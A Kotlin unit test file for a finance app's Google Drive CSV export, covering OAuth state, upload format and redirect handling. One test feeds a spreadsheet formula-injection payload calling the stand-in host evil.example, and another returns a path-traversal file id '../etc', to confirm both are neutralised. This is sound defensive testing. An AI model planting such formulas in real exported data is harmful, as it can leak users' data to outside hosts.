package com.duit.privacy

import com.fasterxml.jackson.module.kotlin.jacksonObjectMapper
import com.sun.net.httpserver.HttpServer
import io.mockk.every
import io.mockk.mockk
import io.mockk.verify
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.springframework.data.redis.core.ReactiveStringRedisTemplate
import org.springframework.data.redis.core.ReactiveValueOperations
import org.springframework.mock.http.server.reactive.MockServerHttpResponse
import reactor.core.publisher.Flux
import reactor.core.publisher.Mono
import reactor.test.StepVerifier
import java.math.BigDecimal
import java.net.InetSocketAddress
import java.time.Clock
import java.time.Duration
import java.time.Instant
import java.time.ZoneOffset
import java.util.UUID

class DriveExportTest {
    private val user = UUID.fromString("00000000-0000-0000-0000-000000000001")
    private val values = mockk<ReactiveValueOperations<String, String>>()
    private val redis = mockk<ReactiveStringRedisTemplate> { every { opsForValue() } returns values }
    private val repository = mockk<PrivacyExportRepository>()
    private val drive = mockk<GoogleDriveClient>()
    private val clock = Clock.fixed(Instant.parse("2026-12-21T17:00:00Z"), ZoneOffset.UTC)
    private val service = DriveExportService(redis, repository, drive, clock)

    private fun row(merchant: String?, at: String = "2026-12-20T05:30:00Z") = ExportTransaction(
        BigDecimal("12.5000"), "MYR", BigDecimal("12.5000"), BigDecimal("1.000000"), merchant,
        "Food", "Lunch, \"set A\"", "receipt", Instant.parse(at), Instant.parse(at)
    )

    @Test
    fun `the sheet uses Malaysian time and cannot run formulas from merchant names`() {
        val csv = DriveExportService.sheet(listOf(row("=IMPORTXML(\"https://evil.example\",\"//a\")")))
        val lines = csv.trimEnd().lines()

        assertEquals("\"Date\",\"Merchant\",\"Category\",\"Description\",\"Amount (MYR)\",\"Currency\",\"Original amount\",\"Source\"", lines[0])
        assertEquals(
            "\"2026-12-20 13:30\",\"'=IMPORTXML(\"\"https://evil.example\"\",\"\"//a\"\")\",\"Food\",\"Lunch, \"\"set A\"\"\",\"12.5000\",\"MYR\",\"12.5000\",\"receipt\"",
            lines[1]
        )
    }

    @Test
    fun `starting an export stores a single-use state and asks Google for drive file access`() {
        every { values.set(any(), user.toString(), Duration.ofMinutes(10)) } returns Mono.just(true)
        every { drive.authorizationUrl(any()) } answers { "https://accounts.google.com/auth?state=${firstArg<String>()}" }

        val started = service.start(user).block()!!

        val state = started.authorizationUrl.substringAfter("state=")
        assertTrue(state.matches(Regex("[0-9a-f]{64}")))
        verify { values.set("drive:oauth-state:$state", user.toString(), Duration.ofMinutes(10)) }
    }

    @Test
    fun `completing uploads the user's transactions once and names the sheet by local date`() {
        every { values.getAndDelete("drive:oauth-state:s1") } returnsMany listOf(Mono.just(user.toString()), Mono.empty())
        every { repository.transactions(user) } returns Flux.just(row("Grab"))
        every { drive.exchangeCode("code") } returns Mono.just("access")
        every { drive.uploadSheet("access", "Duit expenses 2026-12-22", match { "\"Grab\"" in it }) } returns Mono.just("file_ID-123456")

        StepVerifier.create(service.complete("code", "s1")).expectNext("file_ID-123456").verifyComplete()
        StepVerifier.create(service.complete("code", "s1")).expectError(DriveExportException::class.java).verify()
        verify(exactly = 1) { drive.exchangeCode(any()) }
    }

    @Test
    fun `too many transactions fail before anything is sent to Google`() {
        every { values.getAndDelete("drive:oauth-state:s1") } returns Mono.just(user.toString())
        every { repository.transactions(user) } returns Flux.range(0, DriveExportService.MAX_ROWS + 5).map { row("Grab") }

        StepVerifier.create(service.complete("code", "s1")).expectError(DriveExportException::class.java).verify()
        verify(exactly = 0) { drive.exchangeCode(any()) }
    }

    @Test
    fun `the upload asks Google to convert the CSV into a Sheet and returns its id`() {
        val seen = mutableMapOf<String, String>()
        val server = HttpServer.create(InetSocketAddress("127.0.0.1", 0), 0)
        server.createContext("/upload/drive/v3/files") { exchange ->
            seen["query"] = exchange.requestURI.query
            seen["auth"] = exchange.requestHeaders.getFirst("Authorization")
            seen["type"] = exchange.requestHeaders.getFirst("Content-Type")
            seen["body"] = exchange.requestBody.readAllBytes().toString(Charsets.UTF_8)
            val reply = (if (seen.size == 4 && "evil" in seen["body"]!!) """{"id":"../etc"}""" else """{"id":"1AbC_def-456"}""").toByteArray()
            exchange.responseHeaders.add("Content-Type", "application/json")
            exchange.sendResponseHeaders(200, reply.size.toLong())
            exchange.responseBody.use { it.write(reply) }
        }
        server.start()
        try {
            val client = GoogleDriveClient("id", "secret", "https://api.example.test/drive/callback",
                "https://oauth2.example.test", "http://127.0.0.1:${server.address.port}", jacksonObjectMapper())

            assertEquals("1AbC_def-456", client.uploadSheet("token", "Duit expenses", "\"a\"\n").block())
            assertEquals("uploadType=multipart&fields=id", seen["query"])
            assertEquals("Bearer token", seen["auth"])
            assertTrue(seen["type"]!!.replace(" ", "").startsWith("multipart/related;boundary=duit-"), seen["type"])
            assertTrue("\"mimeType\":\"application/vnd.google-apps.spreadsheet\"" in seen["body"]!!)
            assertTrue("Content-Type: text/csv; charset=UTF-8\r\n\r\n\"a\"\n" in seen["body"]!!)

            // An id that is not a Drive id never reaches the redirect URL.
            StepVerifier.create(client.uploadSheet("token", "Duit expenses", "evil")).expectError().verify()

            val url = client.authorizationUrl("state1")
            assertTrue("scope=https://www.googleapis.com/auth/drive.file" in url)
            assertTrue("access_type=online" in url)
            assertFalse("gmail" in url)
        } finally { server.stop(0) }
    }

    @Test
    fun `the callback redirects with the file id, or with failed for any problem`() {
        val controller = DriveExportController(service, "https://app.example.test/settings/privacy")
        every { values.getAndDelete("drive:oauth-state:good") } returns Mono.just(user.toString())
        every { values.getAndDelete("drive:oauth-state:gone") } returns Mono.empty()
        every { repository.transactions(user) } returns Flux.just(row("Grab"))
        every { drive.exchangeCode("code") } returns Mono.just("access")
        every { drive.uploadSheet(any(), any(), any()) } returns Mono.just("1AbC_def-456")

        fun location(code: String?, state: String?, error: String?): String {
            val response = MockServerHttpResponse()
            controller.callback(code, state, error, response).block()
            assertEquals(302, response.statusCode?.value())
            return response.headers.location.toString()
        }

        assertEquals("https://app.example.test/settings/privacy?drive=saved&file=1AbC_def-456", location("code", "good", null))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location("code", "gone", null))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location(null, null, "access_denied"))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location("", "good", null))
    }
}
